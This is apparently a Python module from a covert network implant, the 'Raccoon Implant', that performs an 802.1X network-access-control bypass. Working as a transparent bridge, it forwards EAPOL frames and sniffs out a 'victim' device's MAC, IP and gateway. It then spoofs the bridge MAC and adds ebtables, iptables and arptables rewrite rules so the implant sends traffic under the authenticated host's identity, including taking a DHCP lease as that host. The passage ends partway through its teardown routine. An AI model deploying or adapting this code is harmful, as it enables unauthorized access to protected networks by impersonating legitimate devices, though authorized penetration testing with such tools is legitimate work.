#!/usr/bin/env python3
"""
802.1X NAC bypass for the Raccoon Implant.

Technique (inline transparent bridge):
  [Switch] ←eth0— [Raccoon Pi] —eth1→ [Authenticated Device]

Phase 1 — Passive: bridge forwards all traffic including EAPOL (0x888E)
          so the downstream device stays authenticated.
Phase 2 — Discovery: sniff traffic on the bridge to learn the downstream
          device's MAC, IP, and the gateway MAC.
Phase 3 — Active: apply ebtables/iptables rules so the implant can
          originate its own traffic using the victim's MAC+IP while
          still forwarding the victim's real traffic transparently.

Based on:
  - https://github.com/scipag/nac_bypass
  - https://github.com/p292/NACKered
"""

import logging
import re
import shlex
import subprocess
import threading
import time
from typing import Optional

logger = logging.getLogger("raccoon.nac")

# This sequence's own DHCP client files. Both of the files dhclient keeps
# -- the pid and the leases -- are per-invocation state, and both of this
# project's clients used the defaults: so they shared
# `/var/run/dhclient.pid`, and `dhclient -r` ends whatever that names,
# which made the teardown here kill the *radio rung's* client and leave
# this one renewing a lease taken under the host's identity. `/run` is
# tmpfs on the images this ships on, so neither file survives a reboot;
# the default lease file is mode 0644 under `/var/lib/dhcp` and names
# the address this implant took as the host, its gateway and its
# resolver.
# Longer than dhclient's own 60 s give-up, so that the client's answer
# is what ends this and the deadline is only the backstop; and shorter
# than rung 4's own 180 s watch, so a wedged client is killed before the
# poller gives up on the sequence.
_NAC_DHCP_TIMEOUT = 90
_NAC_DHCP_PID = "/run/raccoon-nac.pid"
_NAC_DHCP_LEASE = "/run/raccoon-nac.leases"


def _lease_fields(path: str):
    """`(address, prefix, router)` from a dhclient lease file.

    A copy of `beacon.py`'s `_radio_lease`, held against it by a test,
    for the reason that file states about every copy in this project:
    `beacon.py` is served as source to drop-box builds and may not
    import from the repository, and this module may not import *it*
    either -- that would pull the whole beacon into a component that
    needs fifteen lines.

    It is needed because the client runs with `-sf /bin/true`: dhclient's
    own script installs the address, and it answers a **release** with
    `ip -4 addr flush dev <iface>`, which would take every address on the
    bridge -- including the one an operator manages this implant on --
    and nothing can put that back. So the lease is read and the address
    installed by hand, exactly as the radio rung does it.

    Per `lease {` block, which is the other reader's rule and the reason
    it has one: the newest `fixed-address` with the newest subnet mask
    found anywhere in the file is an address paired with the mask of a
    network it was never on.
    """
    try:
        with open(path, "r") as handle:
            text = handle.read()
    except OSError:
        return "", 24, ""
    address = router = ""
    prefix = 24
    for line in text.splitlines():
        line = line.strip().rstrip(";")
        if line.startswith("lease ") or line == "lease":
            address = router = ""
            prefix = 24
        elif line.startswith("fixed-address "):
            address = line.split(None, 1)[1].strip()
        elif line.startswith("option routers "):
            router = line.split(None, 2)[2].strip().split(",")[0].strip()
        elif line.startswith("option subnet-mask "):
            mask = line.split(None, 2)[2].strip()
            try:
                bits = sum(bin(int(part)).count("1")
                           for part in mask.split("."))
            except ValueError:
                continue
            if 0 < bits <= 32:
                prefix = bits
    # Each field refused on its own, which is the other reader's rule:
    # a lease with a good router and a nonsense address answers with the
    # router and no address, and the caller treats "no address" as the
    # failure it is. Checked against ASCII digits rather than
    # `str.isdigit`, which answers True for Unicode digits -- so a
    # fullwidth "１２７" would otherwise reach `ip addr replace` as
    # something nobody typed.
    if not _is_ipv4(address):
        address = ""
    if not _is_ipv4(router):
        router = ""
    return address, prefix, router


def _is_ipv4(value: str) -> bool:
    """Whether `value` is a dotted-quad address and nothing else."""
    parts = (value or "").split(".")
    if len(parts) != 4:
        return False
    for part in parts:
        if not part or len(part) > 3:
            return False
        if any(character not in "0123456789" for character in part):
            return False
        if int(part) > 255:
            return False
    return True


def _run(cmd: str, check: bool = True,
         timeout: Optional[int] = None) -> subprocess.CompletedProcess:
    logger.debug("exec: %s", cmd)
    return subprocess.run(
        shlex.split(cmd),
        capture_output=True,
        text=True,
        check=check,
        timeout=timeout,
    )


def _sysctl_value(name: str) -> Optional[str]:
    """One sysctl's current value, or None if it cannot be read.

    So that a setting this sequence raises is put back to what it was
    rather than to the kernel's default: an operator who had already
    turned it on is not asking for it to be turned off by a teardown.
    """
    try:
        done = _run("sysctl -n %s" % name, check=False)
    except Exception as exc:                        # pragma: no cover
        logger.debug("%s could not be read: %s", name, exc)
        return None
    value = (done.stdout or "").strip()
    return value if done.returncode == 0 and value else None


def _run_quiet(cmd: str, timeout: Optional[int] = None) -> bool:
    """One command, swallowing its exit status. Never raises.

    `timeout` is for the one command here that waits on the network:
    `dhclient` in the foreground. Everything else answers at once, and
    this sequence runs on a thread of its own that `stop()` can only ask
    to finish -- a `subprocess.run` with no deadline cannot be
    interrupted at all, so a wedged client would leave the identity
    half-taken for ever. The radio rung has the same deadline for the
    same reason, and its page says so.
    """
    try:
        r = _run(cmd, check=False, timeout=timeout)
    except subprocess.TimeoutExpired:
        logger.error("%s did not finish within %ss and was killed",
                     cmd.split()[0], timeout)
        return False
    return r.returncode == 0


def _displaced_routes(bridge: str):
    """Every route this sequence is about to destroy, as `ip` prints it.

    Three readings and not one, because two different commands destroy
    routes here and the first form of this read only the narrower one:

      * `ip route replace default` deletes the main table's default
        route silently -- the one `ip route show default` prints;
      * `ip link set <bridge> down` deletes **every** route whose device
        is the bridge, of either family. The ledger says so in its own
        words and then read back the default ones, so a static route and
        every global IPv6 address through the bridge were destroyed with
        nothing able to put them back. A device managed over `br0` lost
        its management route at the first rung-4 attempt -- including on
        the *refusal* path, whose whole purpose is not to touch a host
        the arithmetic never priced -- and again at every boot, because
        the restore re-runs the sequence.

    `proto kernel` entries are skipped: those are the connected routes
    the kernel re-adds by itself when the address comes back.

    Each entry is `(family_flag, spec)`, so the teardown can replay an
    IPv6 route with `ip -6`. Never raises: a missing `ip` leaves the list
    empty, and an empty list restores nothing -- which is the state the
    device was in.
    """
    found = []
    for flag, command, device in (
            ("", "ip route show default", False),
            ("", "ip route show dev %s" % bridge, True),
            ("-6", "ip -6 route show dev %s" % bridge, True)):
        try:
            done = _run(command, check=False)
        except Exception as exc:                    # pragma: no cover
            logger.debug("%s could not be read: %s", command, exc)
            continue
        for line in (done.stdout or "").splitlines():
            spec = line.strip()
            if not spec or "proto kernel" in spec:
                continue
            # **A multipath route** prints as a head line and one
            # `nexthop ...` line per leg, and neither half is a spec
            # `ip route replace` takes.
            if spec.startswith("nexthop "):
                continue
            # **The device, because a `dev`-filtered query does not print
            # it.** `ip route show dev br0` answers `172.31.5.0/24 scope
            # link` with no `dev`, and `ip route replace` of that is "No
            # such device" -- so the first form of this read the routes
            # and could not put a single one of them back, which is the
            # half of the job that was already broken. Measured, both
            # families.
            if device and " dev " not in spec:
                spec = "%s dev %s" % (spec, bridge)
            # And what is left with neither a device nor a gateway is a
            # multipath head: unreplayable, so it is said out loud rather
            # than kept. A route this teardown cannot put back must not
            # be one it claims to have kept.
            if " dev " not in spec and " via " not in spec:
                logger.warning(
                    "nac_bypass: %r is a route this teardown cannot put "
                    "back -- a multipath route is printed as a head and a "
                    "`nexthop` line per leg, and neither is a spec `ip "
                    "route replace` takes. The bridge going down will "
                    "delete it", spec)
                continue
            if (flag, spec) not in found:
                found.append((flag, spec))
    return found


class NACBypass:
    """Manages an 802.1X NAC bypass on a transparent bridge."""

    def __init__(self, config: dict):
        net = config["network"]
        nac_cfg = config.get("nac_bypass", {})

        self.upstream = net["upstream_iface"]
        self.downstream = net["downstream_iface"]
        self.bridge = net["bridge_name"]

        self.victim_mac: Optional[str] = None
        self.victim_ip: Optional[str] = None
        self.gateway_mac: Optional[str] = None
        self.gateway_ip: Optional[str] = None
        self.implant_mac: Optional[str] = None

        self.discovery_timeout = nac_cfg.get("discovery_timeout", 120)
        self.ssh_callback_ip = nac_cfg.get("ssh_callback_ip", "")
        self.ssh_callback_port = nac_cfg.get("ssh_callback_port", 22)
        self.nat_port_range = nac_cfg.get("nat_port_range", "61000-62000")

        self._running = False
        self._phase = "idle"
        # Whether this sequence ever began **installing** anything: set
        # where the first rule goes in, and never cleared, because it is
        # a historical fact about this object and not a state. The way
        # out's rung-4 deadline reads it to tell "the bridge was asked
        # for the host's address and refused" from "the sequence never
        # got that far", and neither `victim_mac` -- set two steps
        # earlier, at discovery -- nor `_phase` can answer that:
        # `stop()` ends at `_phase = "idle"`, the same phase as "never
        # started".
        self._rewrite_attempted = False
        # And whether something is installed **now**, which is the
        # present-tense question a teardown has to ask. The two differ in
        # exactly the state that matters: the read-back refusal and the
        # `_running` check in `apply_rewrite_rules` both tear down and
        # leave the historical flag true, and a teardown keyed on *that*
        # took the bridge down, re-addressed it and brought it up with
        # nothing in the tables -- which is the downstream host's
        # forwarding, for three commands, for nothing.
        self._installed = False
        # What `configure_network` put on the bridge, so that `stop()`
        # can take exactly that off again. It is the *second half* of
        # taking the identity -- the first is the MAC -- and `stop()`
        # undid only the first: `ip link set <bridge> down` does not drop
        # an IPv4 address, so the host's own address, its default route
        # and a detached `dhclient` survived the teardown whose log line
        # says the bridge is transparent again.
        self._address_taken = None
        self._route_taken = None
        self._lease_taken = False
        # Every route this sequence destroys, as `ip` printed it, so
        # that `stop()` can put each back with the right family. See
        # `_displaced_routes`.
        self._route_displaced = []
        # And what `net.ipv6.conf.<bridge>.keep_addr_on_down` was before
        # the sequence raised it, so the teardown leaves the operator's
        # own setting rather than the default.
        self._keep_addr_was = None
        # And the address the bridge had before this sequence changed it,
        # read out of sysfs at the moment of the change. See `stop()`.
        self._mac_taken = None

    # ── Phase 1: EAPOL forwarding ──

    def enable_eapol_forwarding(self):
        """Allow 802.1X EAPOL frames to traverse the bridge (normally dropped)."""
        logger.info("Phase 1 — enabling EAPOL forwarding on bridge %s", self.bridge)

        eapol_group = "01:80:c2:00:00:03"
        _run_quiet(f"ebtables -t filter -D FORWARD -d {eapol_group} -j DROP")

        # **Deleted before it is appended**, because the delete above
        # names a *different* rule: it removes a `-j DROP`, and this
        # appends a `-j ACCEPT`, so nothing ever took the ACCEPT out
        # again. This method runs at the first line of `_run_sequence`
        # and at the end of every `stop()`, and the way out's rung 4
        # re-runs the whole sequence at **every boot** of a device whose
        # identity it has taken -- so the rule set grew by at least two
        # ACCEPTs per boot, for ever, on the bridge's own forwarding
        # path. `ebtables -L` on a recovered device counted this
        # implant's reboots. A delete of a rule that is not there is a
        # non-zero exit and nothing else, which `_run_quiet` swallows.
        _run_quiet(f"ebtables -t filter -D FORWARD -d {eapol_group} -j ACCEPT")

        _run(
            f"ebtables -t filter -A FORWARD -d {eapol_group} -j ACCEPT",
            check=False,
        )

        # Allow all group addresses that 802.1X may use
        try:
            with open("/sys/class/net/{}/bridge/group_fwd_mask".format(self.bridge), "w") as f:
                f.write("8")  # bit 3 = 01:80:c2:00:00:03
        except (FileNotFoundError, PermissionError):
            _run_quiet(
                f"ip link set {self.bridge} type bridge group_fwd_mask 8"
            )

        logger.info("EAPOL forwarding enabled")
        self._phase = "eapol"

    # ── Phase 2: passive discovery ──

    def discover_hosts(self) -> bool:
        """Sniff ARP/IP traffic to learn victim MAC+IP and gateway MAC+IP."""
        logger.info("Phase 2 — discovering hosts (timeout %ds)", self.discovery_timeout)
        self._phase = "discovery"

        self.implant_mac = self._get_iface_mac(self.upstream)

        victim_mac = self._discover_downstream_mac()
        if not victim_mac:
            logger.error("Could not discover downstream device MAC")
            return False
        self.victim_mac = victim_mac
        logger.info("Victim MAC: %s", self.victim_mac)

        gw_mac, gw_ip, victim_ip = self._discover_via_arp()
        if victim_ip:
            self.victim_ip = victim_ip
            logger.info("Victim IP: %s", self.victim_ip)
        if gw_mac:
            self.gateway_mac = gw_mac
            self.gateway_ip = gw_ip
            logger.info("Gateway MAC: %s  IP: %s", self.gateway_mac, self.gateway_ip)

        if not self.victim_ip:
            logger.warning("Victim IP not found — L3 rewriting will be limited")
        if not self.gateway_mac:
            logger.warning("Gateway MAC not found — L2 egress rewriting disabled")

        self._phase = "discovered"
        return True

    def _get_iface_mac(self, iface: str) -> Optional[str]:
        r = _run(f"ip link show {iface}", check=False)
        m = re.search(r"link/ether ([0-9a-f:]{17})", r.stdout)
        return m.group(1) if m else None

    def _discover_downstream_mac(self) -> Optional[str]:
        """Capture first TCP SYN on the downstream interface to get the victim MAC."""
        r = _run(
            f"timeout {min(self.discovery_timeout, 30)} "
            f"tcpdump -i {self.downstream} -c 1 -e -nn 'tcp[13] & 2 != 0'",
            check=False,
        )
        output = r.stdout + r.stderr
        macs = re.findall(r"([0-9a-f]{2}(?::[0-9a-f]{2}){5})", output, re.I)
        for mac in macs:
            if mac.lower() != "ff:ff:ff:ff:ff:ff" and mac.lower() != self.implant_mac:
                return mac.lower()
        return None

    def _discover_via_arp(self) -> tuple:
        """Sniff ARP on the bridge to learn gateway and victim IPs."""
        r = _run(
            f"timeout {min(self.discovery_timeout, 60)} "
            f"tcpdump -i {self.bridge} -c 20 -e -nn arp",
            check=False,
        )
        output = r.stdout + r.stderr

        gateway_mac = None
        gateway_ip = None
        victim_ip = None

        for line in output.splitlines():
            # ARP reply: "aa:bb:cc:dd:ee:ff > 11:22:33:44:55:66, ... is-at aa:bb:cc:dd:ee:ff"
            # ARP request: "aa:bb:cc:dd:ee:ff > ff:ff:ff:ff:ff:ff, ... who-has X.X.X.X tell Y.Y.Y.Y"
            macs_in_line = re.findall(r"([0-9a-f]{2}(?::[0-9a-f]{2}){5})", line, re.I)
            ips_in_line = re.findall(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})", line)

            if self.victim_mac and ips_in_line:
                for mac in macs_in_line:
                    mac_l = mac.lower()
                    if mac_l == self.victim_mac and ips_in_line:
                        victim_ip = ips_in_line[-1]
                    elif mac_l != self.victim_mac and mac_l != "ff:ff:ff:ff:ff:ff":
                        if mac_l != self.implant_mac:
                            gateway_mac = mac_l
                            if ips_in_line:
                                gateway_ip = ips_in_line[0]

        return gateway_mac, gateway_ip, victim_ip

    # ── Phase 3: active bypass ──

    def _go_silent(self):
        """Drop all outbound traffic while rewrite rules are being configured."""
        logger.info("Going silent — dropping all OUTPUT traffic")
        _run_quiet(f"arptables -A OUTPUT -o {self.upstream} -j DROP")
        _run_quiet(f"arptables -A OUTPUT -o {self.downstream} -j DROP")
        _run_quiet(f"iptables -A OUTPUT -o {self.upstream} -j DROP")
        _run_quiet(f"iptables -A OUTPUT -o {self.downstream} -j DROP")

    def _go_live(self):
        """Remove the OUTPUT DROP rules to re-enable traffic."""
        logger.info("Going live — removing OUTPUT DROP rules")
        _run_quiet(f"arptables -D OUTPUT -o {self.upstream} -j DROP")
        _run_quiet(f"arptables -D OUTPUT -o {self.downstream} -j DROP")
        _run_quiet(f"iptables -D OUTPUT -o {self.upstream} -j DROP")
        _run_quiet(f"iptables -D OUTPUT -o {self.downstream} -j DROP")

    def _bridge_mac(self):
        """The bridge's current address as the kernel reports it, or None.

        Read from sysfs rather than parsed out of `ip link`: one file,
        no formatting to follow, and nothing to go wrong on a device
        where `ip` is missing -- which is one of the cases this exists to
        notice.
        """
        try:
            with open("/sys/class/net/%s/address" % self.bridge) as handle:
                return handle.read().strip().lower() or None
        except OSError:
            return None

    def apply_rewrite_rules(self):
        """Set up ebtables + iptables so the implant can originate traffic.

        Returns whether it did. **A bridge that would not take the
        address stops the sequence here**: the read-back below was added
        to keep `_phase` honest, and the rules then went in anyway -- all
        nine of them, including an ebtables SNAT on the switch-facing
        port that matches *because* the rename failed. So the identity
        was taken while the one durable record of that irreversible move
        said it had not been, with the restore path disarmed and the
        one-shot spent. The error message said as much -- "the rewrite
        rules below describe something that did not happen" -- and then
        ran them.
        """
        if not self.victim_mac:
            logger.error("Cannot apply rules without victim MAC")
            return False
        logger.info("Phase 3 — applying L2/L3 rewrite rules")
        self._phase = "spoofing"

        self._go_silent()
        # From here there is something in the tables, so a teardown is
        # not a no-op. Set after `_go_silent` and not before it, because
        # those four DROP rules are the first thing this sequence
        # installs. `_rewrite_attempted` is never cleared -- it answers
        # "was the bridge ever asked" for the rung-4 deadline's record --
        # and `_installed` is cleared by `stop()`, because it answers "is
        # there anything to undo" for the teardown.
        #
        # Moving these lines *above* `_go_silent()` is a mutation no test
        # can kill, and it is recorded here rather than engineered away:
        # `_go_silent` goes through `_run_quiet`, which swallows
        # everything, so it cannot raise -- and nothing observes this
        # object between the two statements. The order is still the right
        # one to write, because the claim the flags make is "something is
        # installed".
        self._rewrite_attempted = True
        self._installed = True

        # Enable bridge-nf-call-iptables so iptables SNAT works on bridged traffic.
        # Write state file so bridge_tap._sync_bridge_nf() preserves this setting.
        _run_quiet("sysctl -w net.bridge.bridge-nf-call-iptables=1")
        try:
            from pathlib import Path
            Path("/tmp/.raccoon_bridge_nf_state").write_text("1")
        except Exception:
            pass

        # Spoof the bridge MAC to match the victim
        #
        # **The last place a refusal can still be free**, and the reason
        # this check is here as well as twice in `_run_sequence`: nothing
        # below reads `_running`, so a caller that refused while this
        # method was running had the identity taken anyway -- the bridge
        # re-addressed, nine rules in, `dhclient` out under a host
        # nothing priced. The way out's rung 4 refuses from a 1 Hz poller
        # in two places, the restore that finds a different host on the
        # port and the deadline, and `victim_mac` is set immediately
        # before a capture that can end inside one poll period. So the
        # window is the ordinary climb and not a corner.
        if not self._running:
            logger.info(
                "NAC bypass was stopped before the bridge took %s, so no "
                "address was changed and everything this sequence "
                "installed is being torn down", self.victim_mac)
            self.stop()
            return False
        # **And the address the bridge actually has**, read out of sysfs
        # immediately before it is changed, because that is the only
        # thing that can put it back. `stop()` used to write
        # `implant_mac` -- the *upstream NIC's* address -- and a Linux
        # bridge takes the **lowest** of its ports' addresses, so on a
        # device whose downstream NIC is the lower one the teardown
        # invented an address the bridge had never had. On the rung-4
        # refusal path, which never changes the MAC at all, that made the
        # teardown the thing that put a second address on an 802.1X port:
        # this page's own definition of a NAC violation, produced by the
        # refusal meant to avoid one. `_bridge_mac` is the reader round
        # nine added for exactly this fact, and it sat eighty lines above
        # unconsulted.
        self._mac_taken = self._bridge_mac()
        # **And the default route, before the bounce that deletes it.**
        # `ip link set <bridge> down` removes every route whose device is
        # the bridge -- measured -- so reading this in
        # `configure_network`, three commands later, could never hold the
        # one route it exists to put back: it caught an unrelated route
        # through another interface and left the device with no way off
        # the box on every path that does not install a replacement.
        self._route_displaced = _displaced_routes(self.bridge)
        # **And the bridge's IPv6 addresses**, which `ip link set
        # <bridge> down` drops: `keep_addr_on_down` defaults to 0, so a
        # static IPv6 management address on the bridge was gone after one
        # bounce with nothing able to put it back -- the same harm this
        # page names for an `ip addr flush`. Set to 1 for the length of
        # the sequence and put back to whatever it was by `stop()`.
        self._keep_addr_was = _sysctl_value(
            "net.ipv6.conf.%s.keep_addr_on_down" % self.bridge)
        _run_quiet("sysctl -w net.ipv6.conf.%s.keep_addr_on_down=1"
                   % self.bridge)
        _run_quiet(f"ip link set {self.bridge} down")
        _run_quiet(f"ip link set dev {self.bridge} address {self.victim_mac}")
        _run_quiet(f"ip link set {self.bridge} up")
        # **Read back, because every command above is `_run_quiet`**, which
        # discards its exit status: a missing `ip`, a kernel that refuses
        # the address, an interface that would not come up, all of them
        # looked like success. `_phase` was set to "active" before the
        # first of them, and the way out's rung 4 reads that phase as its
        # one durable statement that the switch has seen the MAC move --
        # so it would have recorded an irreversible move that never
        # happened, and armed a restore that re-runs the sequence at
        # every boot with no outage and no arithmetic. The phase becomes
        # "active" only if the kernel agrees.
        if self._bridge_mac() != self.victim_mac:
            logger.error(
                "The bridge's MAC is %s and not %s, so this implant's "
                "traffic would not leave under the host's identity: no "
                "rewrite rule has been applied and everything this "
                "sequence installed is being torn down",
                self._bridge_mac(), self.victim_mac)
            # `stop` and nothing else: it ends with `_go_live`, so output
            # stays dropped for the whole teardown -- `_go_silent` exists
            # to keep traffic off the wire "while rewrite rules are being
            # configured", and `stop` restores this implant's own MAC
            # before letting anything out again. Going live first would
            # have let traffic leave under the host's address while the
            # record says the take failed.
            #
            # The `_go_live` used to be here, beside this call, which
            # left the four filter-table DROP rules behind for every
            # *other* caller of `stop()` -- including the way out's
            # rung-4 teardown, where it meant an implant whose own OUTPUT
            # was dropped on both interfaces for good.
            self.stop()
            return False
        self._phase = "active"
        logger.info("Bridge MAC spoofed to %s", self.victim_mac)

        # ── ebtables: L2 MAC rewriting ──
        _run_quiet("ebtables -t nat -F")

        # Outgoing from implant: rewrite src MAC to victim's MAC
        _run_quiet(
            f"ebtables -t nat -A POSTROUTING -s {self.implant_mac} "
            f"-o {self.upstream} -j snat --to-source {self.victim_mac}"
        )

        # Also rewrite on bridge interface (for locally-originated traffic)
        _run_quiet(
            f"ebtables -t nat -A POSTROUTING -s {self.implant_mac} "
            f"-o {self.bridge} -j snat --to-source {self.victim_mac}"
        )

        # Victim's real traffic passes through untouched (bridge forwards normally)
        # But traffic destined for the implant gets rewritten to our real MAC
        if self.gateway_mac:
            _run_quiet(
                f"ebtables -t nat -A PREROUTING -i {self.upstream} "
                f"-s {self.gateway_mac} -d {self.victim_mac} "
                f"-j dnat --to-destination {self.implant_mac}"
            )

        # ── iptables: L3 NAT so implant shares the victim's IP ──
        if self.victim_ip:
            _run_quiet(
                f"iptables -t nat -A POSTROUTING -o {self.bridge} "
                f"-p tcp -j SNAT --to {self.victim_ip}:{self.nat_port_range}"
            )
            _run_quiet(
                f"iptables -t nat -A POSTROUTING -o {self.bridge} "
                f"-p udp -j SNAT --to {self.victim_ip}:{self.nat_port_range}"
            )
            _run_quiet(
                f"iptables -t nat -A POSTROUTING -o {self.bridge} "
                f"-p icmp -j SNAT --to {self.victim_ip}"
            )
            logger.info("iptables SNAT to %s:%s", self.victim_ip, self.nat_port_range)

        # ── arptables: rewrite ARP source to victim MAC ──
        _run_quiet(
            f"arptables -A OUTPUT -o {self.bridge} "
            f"--opcode request -j mangle --mangle-mac-s {self.victim_mac}"
        )
        _run_quiet(
            f"arptables -A OUTPUT -o {self.bridge} "
            f"--opcode reply -j mangle --mangle-mac-s {self.victim_mac}"
        )

        self._go_live()

        logger.info("NAC bypass active — implant can originate traffic as %s / %s",
                     self.victim_mac, self.victim_ip or "unknown IP")
        # **And say so.** This fell off the end returning None, which
        # `_run_sequence`'s new `if not self.apply_rewrite_rules(): return`
        # read as a failure -- so on every *successful* take the sequence
        # stopped before `configure_network`, and the bridge was left
        # with the host's MAC, nine rewrite rules, and no address and no
        # default route. `bridge_tap.setup_bridge` gives it none either,
        # so that call is the only thing in this implant that ever
        # addresses the bridge: the one irreversible move on the ladder
        # was made, the one-shot spent, the record saying it worked, and
        # the channel the whole feature exists to restore absent.
        return True

    def configure_network(self):
        """Give the bridge an IP address (DHCP or static victim IP)."""
        address = gateway = ""
        if self.victim_ip and self.gateway_ip:
            address, gateway = "%s/24" % self.victim_ip, self.gateway_ip
            logger.info("Static IP %s gw %s on %s",
                        address, gateway, self.bridge)
        else:
            logger.info("Running DHCP on %s (MAC already spoofed)", self.bridge)
            # **Its own pid and lease files, one attempt, and no script.**
            #
            # The files, because both of this feature's DHCP clients used
            # dhclient's defaults and so shared `/var/run/dhclient.pid`
            # -- and `dhclient -r` ends whatever that file names. The
            # radio rung runs a client of its own and can run *after*
            # this one, so the release in `stop()` ended the radio's
            # client and left this one, which leased the host's address
            # back twenty seconds after the teardown whose line says the
            # bridge is transparent again.
            #
            # `-1` rather than `-nw`, because `-nw` detaches: a daemon
            # holding a lease taken under the host's MAC, which nothing
            # stopped and which renewed for the life of the device.
            #
            # `-sf /bin/true` and the lease read by hand, because
            # dhclient's own script answers a **release** with
            # `ip -4 addr flush dev <iface>` -- every address on the
            # bridge, including the one `configs/raccoon.yaml` tells an
            # operator to manage this implant on, with nothing able to
            # put it back. The same script is also what rewrote
            # `/etc/resolv.conf`, which the page had to list as a residue
            # nothing could undo; with no script there is nothing to
            # undo.
            got = _run_quiet(
                f"dhclient -1 -sf /bin/true -pf {_NAC_DHCP_PID} "
                f"-lf {_NAC_DHCP_LEASE} {self.bridge}",
                timeout=_NAC_DHCP_TIMEOUT,
            )
            # **Gated on the client's own answer**, which this discarded.
            # `-1` exits 2 having obtained nothing, and the lease file
            # outlives a unit restart -- `/run` is cleared by a reboot and
            # `raccoon-implant.service` restarts always, with the rung-4
            # restore re-running this sequence at every start. So a failed
            # acquire read the *previous* run's record, which `dhclient
            # -r` leaves in place complete with its address and router,
            # and installed an address the server believes is free onto an
            # 802.1X port under the host's MAC -- then pointed the
            # device's only default route at a gateway it had just spent
            # sixty seconds proving it could not reach. `_egress_radio`
            # gates the identical read on the identical exit code twenty
            # lines of comment away.
            if not got:
                logger.error(
                    "dhclient obtained no lease on %s, so nothing was "
                    "configured: the identity is taken and nothing can "
                    "leave under it. Any record left in %s is a previous "
                    "run's and is not used",
                    self.bridge, _NAC_DHCP_LEASE)
                return
            self._lease_taken = True
            leased, prefix, router = _lease_fields(_NAC_DHCP_LEASE)
            if not leased or not router:
                logger.error(
                    "The DHCP lease named no address and gateway this "
                    "sequence could use, so %s has neither: the identity "
                    "is taken and nothing can leave under it",
                    self.bridge)
                return
            address, gateway = "%s/%d" % (leased, prefix), router
            logger.info("DHCP lease %s gw %s on %s",
                        address, gateway, self.bridge)

        # **What `ip route replace` is about to delete**, added to what
        # the bridge bounce already took, so that `stop()` can put both
        # back. `replace` deletes whatever default route the main table
        # holds -- which can be this implant's own way off the box -- and
        # a teardown that deleted only the route it added left the device
        # with none at all: "the predecessor design's hardest anti-goal",
        # in this project's own words, reached by the teardown. `add`
        # instead is not the answer either: it fails with "File exists"
        # and then nothing leaves under the identity this rung just took.
        for route in _displaced_routes(self.bridge):
            if route not in self._route_displaced:
                self._route_displaced.append(route)

        # `replace` and not `add`, and **no flush**. The flush that stood
        # here deleted every address on the bridge; `replace` is also what
        # makes a second run idempotent, and the restore runs one at every
        # boot.
        _run_quiet(f"ip addr replace {address} dev {self.bridge}")
        _run_quiet(f"ip route replace default via {gateway} "
                   f"dev {self.bridge}")
        # **Remembered, because `stop()` has to undo exactly this.** Not
        # re-derived there from `victim_ip`: a teardown that guessed would
        # delete an address this method never added, and on the DHCP arm
        # there is no `victim_ip` to guess from at all.
        self._address_taken = address
        self._route_taken = gateway

    # ── Lifecycle ──

    def start(self):
        """Run the full NAC bypass sequence in a background thread."""
        self._running = True
        t = threading.Thread(target=self._run_sequence, daemon=True, name="nac-bypass")
        t.start()

    def _run_sequence(self):
        try:
            self.enable_eapol_forwarding()

            logger.info("Waiting 10s for 802.1X auth to complete...")
            time.sleep(10)

            if not self._running:
                logger.info("NAC bypass was stopped before discovery; the "
                            "bridge remains transparent")
                return

            if not self.discover_hosts():
                logger.error("Host discovery failed — bridge remains transparent")
                return

            # **`stop()` can stop it, and this is what makes that true.**
            # `stop()` sets `_running` false and tears down whatever is
            # installed; nothing here read the flag, so a caller that
            # stopped the bypass during discovery -- which runs tcpdump
            # for up to a minute after the MAC is known -- had the rules
            # applied afterwards anyway, on the identity it had just
            # refused. The way out's rung 4 restore does exactly that
            # when it finds a different host on the port than the one its
            # arithmetic priced, and the refusal was a no-op.
            if not self._running:
                logger.info("NAC bypass was stopped after discovering %s, "
                            "so no rewrite rule was applied and this "
                            "implant's own MAC is unchanged", self.victim_mac)
                return

            if not self.apply_rewrite_rules():
                return
            # One more read, because `configure_network` is the other
            # half of taking the identity: it puts the host's own address
            # and default route on the bridge when discovery learned
            # them, and asks DHCP for one as that host when it did not.
            # A refusal that landed between these two calls was a refusal
            # that still did that.
            if not self._running:
                logger.info(
                    "NAC bypass was stopped once the rewrite rules were in, "
                    "so no address was requested as %s and everything is "
                    "being torn down", self.victim_mac)
                self.stop()
                return
            self.configure_network()

            from software.notifications import get_notifier
            notifier = get_notifier()
            if notifier:
                notifier.notify(
                    "nac_bypass",
                    "NAC bypass active",
                    victim_mac=self.victim_mac,
                    victim_ip=self.victim_ip or "unknown",
                    gateway_mac=self.gateway_mac or "unknown",
                    gateway_ip=self.gateway_ip or "unknown",
                )

            logger.info("NAC bypass sequence complete")
        except Exception as e:
            logger.error("NAC bypass failed: %s", e, exc_info=True)

    def stop(self):
        """Remove all rewrite rules and restore original state."""
        self._running = False
        logger.info("Tearing down NAC bypass rules")

        _run_quiet("ebtables -t nat -F")
        _run_quiet("iptables -t nat -F")
        # Flush arptables mangle rules but keep filter intact
        _run_quiet(
            f"arptables -D OUTPUT -o {self.bridge} "
            f"--opcode request -j mangle --mangle-mac-s {self.victim_mac}"
        )
        _run_quiet(
            f"arptables -D OUTPUT -o {self.bridge} "
            f"--opcode reply -j mangle --mangle-mac-s {self.victim_mac}"
        )

        # ── The other half of the identity: the address ──
        #
        # `configure_network` gives the bridge the host's own IP and
        # default route, or asks DHCP for a lease as that host. Nothing
        # here undid any of it, and `ip link set <bridge> down` does not
        # drop an IPv4 address -- so after a teardown whose own line says
        # "bridge transparent" the implant still answered ARP for the
        # authenticated workstation's address under a second MAC and
        # sourced its traffic from it. That is this page's own definition
        # of a NAC violation, produced by the teardown meant to avoid
        # one.
        #
        # Exactly what was added, in the reverse order, and while the
        # bridge still wears the host's MAC: a DHCP release has to come
        # from the address that holds the lease.
        if self._lease_taken:
            # Releases the lease and ends the detached client, which was
            # renewing for the life of the device. The release may not
            # reach the server -- `_go_silent`'s rules may still be in --
            # and that is the smaller residue: a lease held until it
            # expires, against a client that renews for ever. The pid
            # and lease files are this client's own, so this cannot end
            # the radio rung's client instead, which is what the shared
            # defaults did.
            _run_quiet(
                f"dhclient -r -sf /bin/true -pf {_NAC_DHCP_PID} "
                f"-lf {_NAC_DHCP_LEASE} {self.bridge}"
            )
            self._lease_taken = False
        if self._route_taken:
            _run_quiet(
                f"ip route del default via {self._route_taken} "
                f"dev {self.bridge}"
            )
            self._route_taken = None
        if self._address_taken:
            _run_quiet(f"ip addr del {self._address_taken} dev {self.bridge}")
            self._address_taken = None
        # Restore bridge-nf-call-iptables to transparent bridging default
        _run_quiet("sysctl -w net.bridge.bridge-nf-call-iptables=0")
        try:
            from pathlib import Path
